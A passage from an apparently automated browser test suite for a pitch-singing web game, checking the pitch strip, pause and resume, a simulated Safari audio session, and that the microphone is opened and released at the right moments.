        took && slid && w.touch.on && Math.abs(w.touch.midi - note) < 0.08,
        `took ${took}, slid ${slid}, then ${w.touch.on} ${w.touch.midi.toFixed(3)} for ${note}`,
      ]);

      // slide: the pitch follows the finger with no steps, and stops at the end of the strip
      const between = (v.yOf[pitches[1]] + v.yOf[pitches[2]]) / 2;
      await page.mouse.move(x, between, { steps: 4 });
      await sleep(120);
      w = await look(page);
      const want = (pitches[1] + pitches[2]) / 2;
      out.push([`strip, ${tag}: between two marks the pitch is between them`, Math.abs(w.touch.midi - want) < 0.08, `${w.touch.midi.toFixed(3)} for ${want}`]);
      await page.mouse.move(x, 1, { steps: 6 });
      await sleep(200);
      w = await look(page);
      out.push([`strip, ${tag}: sliding off the top plays the top of the strip and no higher`, w.touch.on && Math.abs(w.touch.midi - (w.hi + 0.5)) < 0.01, `${w.touch.midi}`]);
      await page.mouse.up();
      await sleep(200);
      w = await look(page);
      out.push([`strip, ${tag}: letting go ends the note, and the marker dims where it was`, w.touch.on === false && !!w.at && w.at.live === false, JSON.stringify({ touch: w.touch, at: w.at })]);

      // a press anywhere else plays the pitch at that height on the strip
      await page.mouse.move(v.vw / 2, v.yOf[pitches[2]]);
      await page.mouse.down();
      await sleep(150);
      w = await look(page);
      out.push([`strip, ${tag}: a press in the middle of the screen plays the pitch the strip has at that height`, w.touch.on && Math.abs(w.touch.midi - pitches[2]) < 0.08, `${w.touch.midi.toFixed(3)} for ${pitches[2]}`]);
      await page.mouse.up();

      // the arrow keys stay on the strip too
      for (let i = 0; i < 30; i++) await page.keyboard.press('ArrowDown');
      w = await look(page);
      out.push([`strip, ${tag}: the arrow keys stop at its lowest mark`, w.touch.midi === w.lo, `${w.touch.midi} for ${w.lo}`]);
      out.push([`strip, ${tag}: no console errors`, s.problems.length === 0, s.problems.join(' | ')]);
      if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `strip-${tag.replace(/ /g, '-')}.png`) });

      if (side === 'right') {
        await page.reload();
        await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
        await page.click('#modes button[data-mode="listen"]');
        await page.click(`button.song[data-id="${song.id}"]`);
        await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
        const again = await look(page);
        out.push([`strip, ${tag}: the side chosen is remembered`, !!again.rect && again.rect.x + again.rect.w >= again.vw - 12, JSON.stringify(again.rect)]);
      }
    } finally {
      await s.browser.close();
    }
  }

  // Demo mode: nobody presses anything, and the marker follows the tune.
  {
    const s = await open({ viewport: { width: 900, height: 600 } });
    try {
      const { page } = s;
      await page.click('#modes button[data-mode="listen"]');
      await page.click(`button.song[data-id="${song.id}"]`);
      await page.waitForFunction(() => window.__zx.game.state === 'playing' && window.__zx.game.voiced, null, { timeout: 20000 });
      let ok = 0;
      let seen = 0;
      const notes = new Set();
      // the chorus stays on one note for its first bars: keep looking until the tune has moved
      for (let i = 0; i < 130 && (i < 40 || notes.size < 2); i++) {
        const v = await look(page);
        if (v.voiced && v.at) {
          seen++;
          const where = v.rect.y + (v.hi + 0.5 - v.at.midi) * v.semi;
          if (v.at.live && Math.abs(v.at.midi - v.ship) < 0.6 && Math.abs(v.at.y - where) < 1.5) ok++;
          notes.add(v.at.name);
        }
        await sleep(90);
      }
      out.push(['strip, demo: the marker follows the tune', seen >= 15 && ok >= seen * 0.9, `${ok} of ${seen} looks`]);
      out.push(['strip, demo: and names more than one note as the tune moves', notes.size >= 2, [...notes].join(' ')]);

      // a tune four octaves wide: the strip still fits, and its names do not run together
      const wide = await page.evaluate(() => {
        const z = window.__zx;
        const tune = JSON.parse(JSON.stringify(z.game.song));
        tune.id = 'wide';
        tune.notes.forEach((n, i) => (n.midi = 36 + ((i * 7) % 49)));
        tune.minMidi = 36;
        tune.maxMidi = 84;
        z.startSong(tune, 'listen');
        return true;
      });
      await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
      const v = await look(page);
      const r = v.rect || { x: -1, y: -1, w: 0, h: 0 };
      const gaps = v.named.slice(1).map((m, i) => (m - v.named[i]) * v.semi);
      out.push(['strip, a four-octave tune: the strip still fits under the bar, on the screen and clear of the meter', wide && r.h >= 120 && r.y >= v.top && r.y + r.h <= v.bottomEdge + 0.5 && apart(r, v.meter), JSON.stringify(v.rect)]);
      out.push(['strip, a four-octave tune: names keep their distance', v.named.length >= 3 && gaps.every((g) => g >= 13), `${v.named.length} names, closest ${Math.min(...gaps).toFixed(1)} px`]);
      out.push(['strip, demo: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
      if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'strip-wide.png') });
    } finally {
      await s.browser.close();
    }
  }
  return out;
}

async function flowKeyboardPause() {
  const song = songById('warm-up');
  const s = await open({ viewport: { width: 900, height: 600 } });
  const out = [];
  try {
    const { page } = s;
    await page.click('#modes button[data-mode="touch"]');
    await page.click(`button.song[data-id="${song.id}"]`);
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    await page.keyboard.down('ArrowUp');
    let st = await state(page);
    out.push(['keyboard: up arrow sounds one semitone above the lowest note', st.touch.on && st.touch.midi === song.minMidi + 1, JSON.stringify(st.touch)]);
    await page.keyboard.up('ArrowUp');
    st = await state(page);
    out.push(['keyboard: releasing the key stops the sound', st.touch.on === false, JSON.stringify(st.touch)]);
    await page.keyboard.down(' ');
    await page.keyboard.down('ArrowDown');
    await page.keyboard.up('ArrowDown');
    st = await state(page);
    out.push(['keyboard: space sustains while stepping down', st.touch.on && st.touch.midi === song.minMidi, JSON.stringify(st.touch)]);
    await page.keyboard.up(' ');

    // pause and resume
    await sleep(600);
    await page.keyboard.press('Escape');
    await page.waitForFunction(() => window.__zx.game.state === 'paused');
    const p1 = await page.evaluate(() => ({ beat: window.__zx.game.beat, ctx: window.__zx.audio.ctx.state, sheet: !document.querySelector('#pause').hidden }));
    await sleep(1200);
    const p2 = await page.evaluate(() => ({ beat: window.__zx.game.beat, ctx: window.__zx.audio.ctx.state }));
    out.push(['pause: sheet shown, sound suspended', p1.sheet && p2.ctx === 'suspended', `${p1.sheet} ${p2.ctx}`]);
    out.push(['pause: the song does not move on while paused', Math.abs(p2.beat - p1.beat) < 0.05, `${p1.beat.toFixed(2)} → ${p2.beat.toFixed(2)}`]);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'paused.png') });
    await page.click('#btnResume');
    await page.waitForFunction(() => !document.querySelector('#pill').hidden);
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 8000 });
    const p3 = await page.evaluate(() => window.__zx.game.beat);
    out.push(['pause: resumes from where it stopped after a countdown', p3 - p2.beat >= -0.05 && p3 - p2.beat < 0.6, `${p2.beat.toFixed(2)} → ${p3.toFixed(2)}`]);
    await sleep(500);
    const p4 = await page.evaluate(() => window.__zx.game.beat);
    out.push(['pause: the song moves on again', p4 > p3 + 0.2, `${p3.toFixed(2)} → ${p4.toFixed(2)}`]);

    // quit to the list
    await page.click('#btnPause');
    await page.waitForFunction(() => window.__zx.game.state === 'paused');
    await page.click('#btnQuit');
    const back = await page.evaluate(() => ({ menu: !document.querySelector('#menu').hidden, state: window.__zx.game.state, hud: document.querySelector('#hud').hidden }));
    out.push(['pause: quitting returns to the song list', back.menu && back.state === 'idle' && back.hud, JSON.stringify(back)]);

    // the chosen way of playing survives a reload
    await page.reload();
    await page.waitForFunction(() => window.__zx && window.__zx.songs.length > 0);
    const mode = await page.evaluate(() => window.__zx.settings.mode);
    out.push(['settings: the chosen way to play is remembered', mode === 'touch', mode]);
    out.push(['keyboard and pause: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

async function flowDemo() {
  const song = songById('joy-to-the-world');
  const s = await open({ viewport: { width: 844, height: 390 } });
  const out = [];
  try {
    const { page } = s;
    await page.click('#modes button[data-mode="listen"]');
    await page.click(`button.song[data-id="${song.id}"]`);
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    await sleep(3000);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'demo-phone-landscape.png') });
    const r = await waitDone(page, song);
    out.push(['listen: the tune plays through and ends on its own sheet', r.sheet && /That is the tune/.test(r.text), r.text.split('\n')[0]]);
    out.push(['listen: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// No microphone, or permission refused: the game must say so plainly and offer touch.
async function flowMicRefused() {
  const out = [];
  // Headless Chromium has no microphone, which gives the first case for real. It cannot
  // show a permission prompt to refuse, so the second case makes the browser call answer
  // the way a refusal does.
  const refuse = () => {
    navigator.mediaDevices.getUserMedia = () => Promise.reject(new DOMException('Permission denied', 'NotAllowedError'));
  };
  const cases = [
    ['no microphone', undefined, /No microphone was found/],
    ['refused mic', refuse, /access was refused/],
  ];
  for (const [tag, init, expectText] of cases) {
    const s = await open({ viewport: { width: 390, height: 844 }, touch: true, init });
    try {
      const { page } = s;
      const modes = await page.evaluate(() => [...document.querySelectorAll('#modes button')].map((b) => ({ mode: b.dataset.mode, disabled: b.disabled })));
      const micBtn = modes.find((m) => m.mode === 'mic');
      out.push([`${tag}: the instrument choice is offered`, !!micBtn && !micBtn.disabled, JSON.stringify(modes)]);
      await page.click('#modes button[data-mode="mic"]');
      await page.click('button.song[data-id="warm-up"]');
      await page.waitForFunction(() => !document.querySelector('#problem').hidden || window.__zx.game.state !== 'idle', null, { timeout: 15000 });
      const p = await page.evaluate(() => ({
        shown: !document.querySelector('#problem').hidden,
        text: document.querySelector('#problemText').innerText,
        touch: !document.querySelector('#problemTouch').hidden,
        state: window.__zx.game.state,
      }));
      if (wantShots) await page.screenshot({ path: path.join(work, 'shots', `${tag.replace(/ /g, '-')}.png`) });
      out.push([`${tag}: an explanation is shown instead of a dead screen`, p.shown && p.state === 'idle' && expectText.test(p.text), p.text]);
      out.push([`${tag}: touch is offered`, p.touch, '']);
      await page.click('#problemTouch');
      await page.waitForFunction(() => window.__zx.game.state === 'countin' || window.__zx.game.state === 'playing', null, { timeout: 8000 });
      const st = await state(page);
      out.push([`${tag}: the song starts in touch mode`, st.mode === 'touch', st.mode]);
      const errs = s.problems.filter((x) => !/Permission|NotAllowed|NotFound/i.test(x));
      out.push([`${tag}: no console errors`, errs.length === 0, errs.join(' | ')]);
    } finally {
      await s.browser.close();
    }
  }
  return out;
}

// A real getUserMedia stream: Chromium's fake capture device playing a steady E4. And how
// long the game holds on to the microphone: every stream the page is given is watched from
// inside it, so "let go" means the stream's tracks were stopped, not only that the game says so.
function watchStreams() {
  const md = navigator.mediaDevices;
  if (!md || !md.getUserMedia) return;
  const real = md.getUserMedia.bind(md);
  window.__streams = [];
  md.getUserMedia = async (constraints) => {
    const stream = await real(constraints);
    window.__streams.push(stream);
    return stream;
  };
}
const held = (page) =>
  page.evaluate(() => {
    const tracks = (window.__streams || []).flatMap((x) => x.getTracks());
    return { open: window.__zx.mic.open, live: tracks.filter((t) => t.readyState === 'live').length, asked: (window.__streams || []).length };
  });

async function flowRealStream() {
  const song = songById(JBC);
  const sr = 48000;
  const tone = renderTone({ sampleRate: sr, seconds: 4, kind: 'otama', freq: midiToFreq(64) * Math.pow(2, 18 / 1200), amp: 0.25, noise: 0.002, startPhase: 0 });
  const wav = path.join(work, 'steady-e4.wav');
  fs.writeFileSync(wav, encodeWav(tone, sr));
  const s = await open({
    viewport: { width: 640, height: 400 },
    permissions: ['microphone'],
    launchArgs: ['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream', `--use-file-for-fake-audio-capture=${wav}`],
    init: watchStreams,
  });
  const out = [];
  try {
    const { page } = s;
    const atStart = await held(page);
    out.push(['real stream: nothing is asked of the microphone until it is needed', !atStart.open && atStart.asked === 0, JSON.stringify(atStart)]);
    await page.click('#modes button[data-mode="mic"]');
    await page.click('#btnCheck');
    await page.waitForFunction(() => !document.querySelector('#check').hidden, null, { timeout: 10000 });
    await sleep(2500);
    const c = await page.evaluate(() => ({
      note: document.querySelector('#checkNote').innerText,
      cents: document.querySelector('#checkCents').innerText,
      diag: document.querySelector('#diag').innerText,
      open: window.__zx.mic.open,
      virtual: window.__zx.mic.virtual,
    }));
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'sound-check.png') });
    out.push(['real stream: the sound check opens the microphone', c.open && !c.virtual, `${c.open} ${c.virtual}`]);
    out.push(['real stream: the sound check names the note (E)', /^E/.test(c.note.trim()), c.note]);
    out.push(['real stream: and shows it about 18 cents sharp', /\b(1[4-9]|2[0-2]) cents sharp/.test(c.cents), c.cents]);
    await page.click('#btnCheckDone');
    const afterCheck = await held(page);
    out.push(['real stream: closing the sound check lets the microphone go', !afterCheck.open && afterCheck.live === 0 && afterCheck.asked === 1, JSON.stringify(afterCheck)]);

    // a page that is not showing does not listen
    await page.click('#btnCheck');
    await page.waitForFunction(() => window.__zx.mic.open, null, { timeout: 10000 });
    await page.evaluate(() => {
      Object.defineProperty(document, 'hidden', { configurable: true, get: () => true });
      Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' });
      document.dispatchEvent(new Event('visibilitychange'));
    });
    const sheetOpen = await page.evaluate(() => !document.querySelector('#check').hidden);
    const afterHide = await held(page);
    out.push(['real stream: hiding the page closes the sound check and lets the microphone go', !sheetOpen && !afterHide.open && afterHide.live === 0 && afterHide.asked === 2, `sheet ${sheetOpen} ${JSON.stringify(afterHide)}`]);
    await page.evaluate(() => {
      delete document.hidden;
      delete document.visibilityState;
      document.dispatchEvent(new Event('visibilitychange'));
    });

    await page.click(`button.song[data-id="${song.id}"]`);
    const r = await waitDone(page, song);
    const onResults = await held(page);
    out.push(['real stream: the microphone is kept on the results sheet, for a second go', onResults.open && onResults.live === 1, JSON.stringify(onResults)]);
    // E4 is right for the notes that are E and wrong for the rest.
    const spb = 60 / song.bpm;
    let eSec = 0;
    let allSec = 0;
    for (const n of song.notes) {
      allSec += n.dur * spb;
      if (n.midi === 64) eSec += n.dur * spb;
    }
    const share = eSec / allSec;
    out.push(['real stream: a held E scores about the share of the tune that is E', Math.abs(r.accuracy - share) < 0.15, `${pct(r.accuracy)} against ${pct(share)}`]);
    out.push(['real stream: the player was heard', r.heard === true, '']);

    // left alone on the results, the game lets the microphone go by itself
    let idle = onResults;
    const t0 = Date.now();
    while (Date.now() - t0 < 28000) {
      idle = await held(page);
      if (!idle.open) break;
      await sleep(500);
    }
    const waited = (Date.now() - t0) / 1000;
    out.push(['real stream: left on the results, the microphone is let go after about 20 seconds', !idle.open && idle.live === 0 && waited > 14, `${waited.toFixed(0)} s ${JSON.stringify(idle)}`]);
    // flying again asks for it again; leaving for the song list lets it go at once
    await page.click('#btnAgain');
    await page.waitForFunction(() => window.__zx.mic.open && ['countin', 'playing'].includes(window.__zx.game.state), null, { timeout: 15000 });
    const again = await held(page);
    out.push(['real stream: flying again opens it again', again.open && again.live === 1 && again.asked === 4, JSON.stringify(again)]);
    await page.keyboard.press('Escape');
    await page.waitForFunction(() => window.__zx.game.state === 'paused');
    await page.click('#btnQuit');
    const left = await held(page);
    out.push(['real stream: going back to the song list lets it go at once, and no stream is left running', !left.open && left.live === 0 && left.asked === 4, JSON.stringify(left)]);
    out.push(['real stream: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// Safari keeps an audio session for the page (navigator.audioSession) and has a rule about it
// that no other browser has: a page whose session type is anything but 'auto' or
// 'play-and-record' is refused the microphone outright, with "AudioSession category is not
// compatible with audio capture" (WebKit, MediaDevices::getUserMedia). The game says 'playback'
// when it first makes sound, so it has to say 'play-and-record' before it asks. Chromium has no
// such session: this gives it one, with Safari's rule in front of the real microphone request.
// It stands in for the rule as WebKit's source has it, not for Safari.
function actLikeSafari() {
  const md = navigator.mediaDevices;
  if (!md || !md.getUserMedia) return;
  const TYPES = ['auto', 'playback', 'transient', 'transient-solo', 'ambient', 'play-and-record'];
  let type = 'auto';
  window.__session = { types: [], askedAs: [] };
  Object.defineProperty(navigator, 'audioSession', {
    configurable: true,
    value: {
      get type() {
        return type;
      },
      set type(v) {
        if (!TYPES.includes(v)) return;
        type = v;
        window.__session.types.push(v);
      },
    },
  });
  const real = md.getUserMedia.bind(md);
  md.getUserMedia = (constraints) => {
    window.__session.askedAs.push(type);
    if (type !== 'auto' && type !== 'play-and-record') {
      return Promise.reject(new DOMException('AudioSession category is not compatible with audio capture.', 'InvalidStateError'));
    }
    return real(constraints);
  };
}
const sessionOf = (page) => page.evaluate(() => ({ type: navigator.audioSession.type, types: window.__session.types.join(' > '), askedAs: window.__session.askedAs.join(', ') }));

async function flowSafariSession() {
  const sr = 48000;
  const tone = renderTone({ sampleRate: sr, seconds: 4, kind: 'otama', freq: midiToFreq(64), amp: 0.25, noise: 0.002, startPhase: 0 });
  const wav = path.join(work, 'safari-e4.wav');
  fs.writeFileSync(wav, encodeWav(tone, sr));
  const fake = ['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream', `--use-file-for-fake-audio-capture=${wav}`];
  const out = [];
  let s = await open({ viewport: { width: 390, height: 844 }, touch: true, permissions: ['microphone'], launchArgs: fake, init: [watchStreams, actLikeSafari] });
  try {
    const { page } = s;
    const atStart = await sessionOf(page);
    out.push(['safari: nothing is said about the session before there is any sound', atStart.type === 'auto' && atStart.types === '', JSON.stringify(atStart)]);

    // the sound check: the first sound and the microphone in one tap, as on a phone
    await page.click('#modes button[data-mode="mic"]');
    await page.click('#btnCheck');
    await page.waitForFunction(() => !document.querySelector('#check').hidden || !document.querySelector('#problem').hidden, null, { timeout: 15000 });
    // give the check time to hear the note; a refusal is on the screen already
    await page.waitForFunction(() => !document.querySelector('#problem').hidden || /^E/.test(document.querySelector('#checkNote').innerText.trim()), null, { timeout: 15000 }).catch(() => {});
    const c = await page.evaluate(() => ({
      check: !document.querySelector('#check').hidden,
      problem: document.querySelector('#problem').hidden ? '' : document.querySelector('#problemText').innerText,
      note: document.querySelector('#checkNote').innerText,
      diag: document.querySelector('#diag').innerText,
      open: window.__zx.mic.open,
    }));
    const inCheck = await sessionOf(page);
    if (wantShots) await page.screenshot({ path: path.join(work, 'shots', 'safari-sound-check.png') });
    out.push(['safari: the sound check opens instead of saying the microphone could not be started', c.check && !c.problem && c.open, c.problem || `check ${c.check}, open ${c.open}`]);
    if (!c.check) return out; // refused: what it said is in the note above, and there is nothing further to click
    out.push(['safari: the microphone was asked for under a session that can record', inCheck.askedAs === 'play-and-record', JSON.stringify(inCheck)]);
    out.push(['safari: the session said playback for the sound first, then play-and-record', inCheck.types === 'playback > play-and-record', inCheck.types]);
    out.push(['safari: the microphone is heard through it (the check names the note, E)', /^E/.test(c.note.trim()), c.note]);
    out.push(['safari: the details name the session', /audio session: play-and-record/.test(c.diag), c.diag.replace(/\n/g, ' / ')]);
    await page.click('#btnCheckDone');
    const afterCheck = await sessionOf(page);
    const heldAfterCheck = await held(page);
    out.push(['safari: closing the sound check lets the microphone go and says playback again', afterCheck.type === 'playback' && !heldAfterCheck.open && heldAfterCheck.live === 0, `${JSON.stringify(afterCheck)} ${JSON.stringify(heldAfterCheck)}`]);

    // a flight with the instrument
    await page.click('button.song[data-id="warm-up"]');
    await page.waitForFunction(() => !document.querySelector('#problem').hidden || ['countin', 'playing'].includes(window.__zx.game.state), null, { timeout: 15000 });
    const f = await page.evaluate(() => ({
      state: window.__zx.game.state,
      mode: window.__zx.game.mode,
      open: window.__zx.mic.open,
      problem: document.querySelector('#problem').hidden ? '' : document.querySelector('#problemText').innerText,
    }));
    const inFlight = await sessionOf(page);
    out.push(['safari: a song starts with the instrument', ['countin', 'playing'].includes(f.state) && f.mode === 'mic' && f.open && !f.problem, f.problem || JSON.stringify(f)]);
    out.push(['safari: asked under play-and-record again, and recording while it flies', inFlight.askedAs === 'play-and-record, play-and-record' && inFlight.type === 'play-and-record', JSON.stringify(inFlight)]);
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 20000 });
    await page.keyboard.press('Escape');
    await page.waitForFunction(() => window.__zx.game.state === 'paused');
    const paused = await sessionOf(page);
    out.push(['safari: a pause keeps the microphone and its session', paused.type === 'play-and-record' && (await held(page)).live === 1, JSON.stringify(paused)]);
    await page.click('#btnQuit');
    const left = await sessionOf(page);
    const heldLeft = await held(page);
    out.push(['safari: back at the song list the microphone is let go and the session says playback', left.type === 'playback' && !heldLeft.open && heldLeft.live === 0, `${JSON.stringify(left)} ${JSON.stringify(heldLeft)}`]);
    out.push(['safari: the session was only ever switched in that order', left.types === 'playback > play-and-record > playback > play-and-record > playback', left.types]);
    out.push(['safari: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } finally {
    await s.browser.close();
  }

  // Refused by the player, in the same Safari: the session goes back to playback and touch still plays.
  const sayNo = () => {
    const md = navigator.mediaDevices;
    const safari = md.getUserMedia; // Safari's rule first, then the refusal
    md.getUserMedia = (constraints) =>
      safari(constraints).then((stream) => {
        for (const t of stream.getTracks()) t.stop();
        throw new DOMException('Permission denied', 'NotAllowedError');
      });
  };
  s = await open({ viewport: { width: 390, height: 844 }, touch: true, permissions: ['microphone'], launchArgs: fake, init: [actLikeSafari, sayNo] });
  try {
    const { page } = s;
    await page.click('#modes button[data-mode="mic"]');
    await page.click('button.song[data-id="warm-up"]');
    await page.waitForFunction(() => !document.querySelector('#problem').hidden || window.__zx.game.state !== 'idle', null, { timeout: 15000 });
    const p = await page.evaluate(() => ({
      shown: !document.querySelector('#problem').hidden,
      text: document.querySelector('#problemText').innerText,
      state: window.__zx.game.state,
    }));
    const refused = await sessionOf(page);
    out.push(['safari, refused: the player is told that access was refused', p.shown && p.state === 'idle' && /access was refused/.test(p.text), p.text]);
    out.push(['safari, refused: it was asked under play-and-record, and the session is back to playback', refused.askedAs === 'play-and-record' && refused.type === 'playback', JSON.stringify(refused)]);
    await page.click('#problemTouch');
    await page.waitForFunction(() => ['countin', 'playing'].includes(window.__zx.game.state), null, { timeout: 8000 });
    const st = await state(page);
    const inTouch = await sessionOf(page);
    out.push(['safari, refused: the song starts in touch mode, under playback', st.mode === 'touch' && inTouch.type === 'playback', `${st.mode} ${JSON.stringify(inTouch)}`]);
    const errs = s.problems.filter((x) => !/Permission|NotAllowed/i.test(x));
    out.push(['safari, refused: no console errors', errs.length === 0, errs.join(' | ')]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// Pausing a flight that is flown with the microphone: the song waits and goes on from the
// beat it stopped at, however the microphone was let go and opened again in between; a pause
// that lasts does not keep the microphone; and a page out of sight neither listens nor flies.
async function flowMicPause() {
  const song = songById(JBC);
  const sr = 48000;
  const tone = renderTone({ sampleRate: sr, seconds: 4, kind: 'otama', freq: midiToFreq(64), amp: 0.25, noise: 0.002, startPhase: 0 });
  const wav = path.join(work, 'steady-e4-pause.wav');
  fs.writeFileSync(wav, encodeWav(tone, sr));
  const s = await open({
    viewport: { width: 640, height: 400 },
    permissions: ['microphone'],
    launchArgs: ['--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream', `--use-file-for-fake-audio-capture=${wav}`],
    init: watchStreams,
  });
  const out = [];
  const hide = (page) =>
    page.evaluate(() => {
      Object.defineProperty(document, 'hidden', { configurable: true, get: () => true });
      Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' });
      document.dispatchEvent(new Event('visibilitychange'));
    });
  const show = (page) =>
    page.evaluate(() => {
      delete document.hidden;
      delete document.visibilityState;
      document.dispatchEvent(new Event('visibilitychange'));
    });
  const now = (page) =>
    page.evaluate(() => {
      const z = window.__zx;
      return {
        state: z.game.state,
        beat: z.game.beat,
        sound: z.audio.ctx.state,
        clock: z.audio.ctx.currentTime,
        sheet: !document.querySelector('#pause').hidden,
        pill: document.querySelector('#pill').hidden ? '' : document.querySelector('#pill').textContent,
        voiced: z.game.voiced,
      };
    });
  const paused = async (page) => {
    await page.waitForFunction(() => window.__zx.game.state === 'paused' && window.__zx.audio.ctx.state !== 'running', null, { timeout: 8000 });
    return now(page);
  };
  const goesOn = async (page) => {
    await page.waitForFunction(() => window.__zx.game.state === 'playing', null, { timeout: 15000, polling: 20 });
    return now(page);
  };
  const same = (from, to) => to.beat - from.beat < 0.6 && to.beat - from.beat > -0.1; // a beat is about half a second
  const span = (from, to) => `beat ${from.beat.toFixed(2)} to ${to.beat.toFixed(2)}`;
  try {
    const { page } = s;
    await page.click('#modes button[data-mode="mic"]');
    await page.click(`button.song[data-id="${song.id}"]`);
    await page.waitForFunction(() => window.__zx.game.state === 'playing' && window.__zx.game.beat > 2, null, { timeout: 30000 });

    // 1. out of sight in mid-flight
    await hide(page);
    const p1 = await paused(page);
    const h1 = await held(page);
    out.push(['mic pause: out of sight in mid-flight, the flight is paused and the microphone let go', p1.state === 'paused' && !h1.open && h1.live === 0 && h1.asked === 1, JSON.stringify(h1)]);
    await sleep(1200);
    await show(page);
    await page.click('#btnResume');
    await sleep(900); // in the middle of "Resuming in 3"
    const mid = await now(page);
    const hm = await held(page);
    out.push([
      'mic pause: while the player is counted back in, the microphone is open again and the sound, and so the song, still paused',
      mid.state === 'paused' && /Resuming/.test(mid.pill) && hm.open && hm.live === 1 && mid.sound !== 'running' && mid.clock === p1.clock,
      `${mid.state}, sound ${mid.sound}, clock ${p1.clock.toFixed(3)} to ${mid.clock.toFixed(3)}, "${mid.pill}", ${JSON.stringify(hm)}`,
    ]);
    const r1 = await goesOn(page);
    out.push(['mic pause: and the tune goes on from the beat it stopped at', same(p1, r1), span(p1, r1)]);
    await sleep(1200);
    const heard = await now(page);
    const h2 = await held(page);
    out.push(['mic pause: the flight hears the player again', heard.voiced === true && h2.open && h2.live === 1 && h2.asked === 2, `voiced ${heard.voiced} ${JSON.stringify(h2)}`]);

    // 2. a pause that lasts
    await page.keyboard.press('p');
    const p2 = await paused(page);
    const hp = await held(page);
    out.push(['mic pause: paused by the player, the microphone is kept for a short break', hp.open && hp.live === 1, JSON.stringify(hp)]);
    let idle = hp;
    const t0 = Date.now();
    while (Date.now() - t0 < 28000) {
      idle = await held(page);
      if (!idle.open) break;
      await sleep(500);
    }
    const waited = (Date.now() - t0) / 1000;
    out.push(['mic pause: and let go after about 20 seconds of it', !idle.open && idle.live === 0 && waited > 14, `${waited.toFixed(0)} s ${JSON.stringify(idle)}`]);
    await page.click('#btnResume');
    const r2 = await goesOn(page);
    const h3 = await held(page);
    out.push(['mic pause: resuming opens it again and goes on from the same beat', h3.open && h3.live === 1 && h3.asked === 3 && same(p2, r2), `${span(p2, r2)} ${JSON.stringify(h3)}`]);
    // it stays open now that the flight is going on: the idle timer of the pause is gone
    await sleep(1500);

    // 3. out of sight while being counted back in
    await page.keyboard.press('p');
    const p3 = await paused(page);
    await page.click('#btnResume');
    await sleep(500);
    await hide(page);
    await sleep(2600); // the count would have run out by now
    const st = await now(page);
    const h4 = await held(page);
    out.push([
      'mic pause: out of sight while being counted back in, the flight stays paused, with the pause sheet up and the microphone let go',
      st.state === 'paused' && st.sheet && st.pill === '' && st.sound !== 'running' && !h4.open && h4.live === 0,
      `${st.state}, sheet ${st.sheet}, "${st.pill}", sound ${st.sound}, ${JSON.stringify(h4)}`,
    ]);
    await show(page);
    await page.click('#btnResume');
    const r3 = await goesOn(page);
    const h5 = await held(page);
    out.push(['mic pause: and it still goes on from the same beat afterwards', same(p3, r3) && h5.open && h5.live === 1, `${span(p3, r3)} ${JSON.stringify(h5)}`]);

    // 4. the sound check, left by another sheet opening over it
    await page.keyboard.press('p');
    await paused(page);
    await page.click('#btnQuit');
    await page.click('#btnCheck');
    await page.waitForFunction(() => window.__zx.mic.open && !document.querySelector('#check').hidden, null, { timeout: 10000 });
    await page.setInputFiles('#midiFile', { name: 'silent-night.mid', mimeType: 'audio/midi', buffer: Buffer.from(midiOf('silent-night')) });
    await page.waitForFunction(() => !document.querySelector('#import').hidden, null, { timeout: 8000 });
    const h6 = await held(page);
    const checkGone = await page.evaluate(() => document.querySelector('#check').hidden);
    out.push(['mic pause: a sound check ended by another sheet opening over it lets the microphone go', checkGone && !h6.open && h6.live === 0, JSON.stringify(h6)]);
    await page.click('#importCancel');
    // and opening the sound check while it is open does not end it
    await page.click('#btnCheck');
    await page.waitForFunction(() => window.__zx.mic.open, null, { timeout: 10000 });
    await page.evaluate(() => document.querySelector('#btnCheck').click());
    await sleep(600);
    const h7 = await held(page);
    out.push(['mic pause: asking for the sound check while it is open leaves it open and listening', h7.open && h7.live === 1, JSON.stringify(h7)]);
    await page.click('#btnCheckDone');
    const h8 = await held(page);
    out.push(['mic pause: nothing is left listening at the end', !h8.open && h8.live === 0, JSON.stringify(h8)]);
    out.push(['mic pause: no console errors', s.problems.length === 0, s.problems.join(' | ')]);
  } catch (err) {
    // what was seen up to here still counts
    out.push(['mic pause: ran to the end', false, String(err && err.message ? err.message : err).split('\n')[0]]);
  } finally {
    await s.browser.close();
  }
  return out;
}

// The two-file build inside somebody else's page, the way a preview viewer shows it:
// a cross-origin frame with no microphone permission, with and without a sandbox
// (which also takes away storage).
function serveDir(dir) {
  const types = { '.html': 'text/html; charset=utf-8', '.png': 'image/png', '.js': 'text/javascript; charset=utf-8', '.webmanifest': 'application/manifest+json' };
  const server = http.createServer((req, res) => {
    const name = decodeURIComponent(new URL(req.url, 'http://x').pathname).replace(/^\/+/, '') || 'index.html';
    const file = path.join(dir, path.normalize(name));
    if (!file.startsWith(dir) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) {
      res.writeHead(404);
      res.end('not found');
      return;
    }
    res.writeHead(200, { 'content-type': types[path.extname(file)] || 'application/octet-stream' });
    fs.createReadStream(file).pipe(res);
  });
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server)));
